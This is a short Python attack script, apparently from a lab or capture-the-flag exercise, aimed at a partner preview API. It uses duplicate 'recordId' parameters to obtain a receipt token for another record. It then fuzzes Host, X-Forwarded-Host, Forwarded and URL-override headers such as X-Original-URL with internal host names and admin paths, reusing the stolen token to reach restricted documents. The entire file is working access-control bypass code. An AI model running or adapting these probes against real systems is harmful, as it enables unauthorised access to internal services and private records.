from lib import *
import re
s=sess()
P='/api/partners/atlas/preview'
t=req(s,'GET',P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
hosts=['renderer','renderer-preview','renderer.internal','renderer.local','preview','atlas','atlas.internal','internal','eclipse','admin','localhost','127.0.0.1','render','documents','renderer:8080','preview.eclipse','renderer.eclipse','atlas-preview','legacy']
paths=['/','/api/records','/preview','/render','/api/preview','/api/render','/healthz','/api/documents/DOC-4301','/api/partners/atlas/preview?recordId=rec-eclipse-772']
base={p:(lambda r:(r.status_code,r.text))(req(s,'GET',p)) for p in paths}
for h in hosts:
  for hdrname in ['Host','X-Forwarded-Host','X-Host','X-Original-Host','Forwarded']:
    for p in paths:
        hv= f'host={h}' if hdrname=='Forwarded' else h
        r=req(s,'GET',p,headers={hdrname:hv,'Authorization':'Bearer '+t,'X-Receipt':t})
        if (r.status_code,r.text)!=base[p]: print(hdrname,h,p,r.status_code,r.text[:200],flush=True)
for hn in ['X-Original-URL','X-Rewrite-URL','X-Forwarded-Path','X-Forwarded-Prefix','X-Script-Name']:
  for v in ['/api/documents/DOC-4301','/renderer','/admin','/api/render','/internal']:
    for p in ['/','/api/records']:
        r=req(s,'GET',p,headers={hn:v})
        if (r.status_code,r.text)!=base[p]: print(hn,v,p,r.status_code,r.text[:200],flush=True)
print('done')
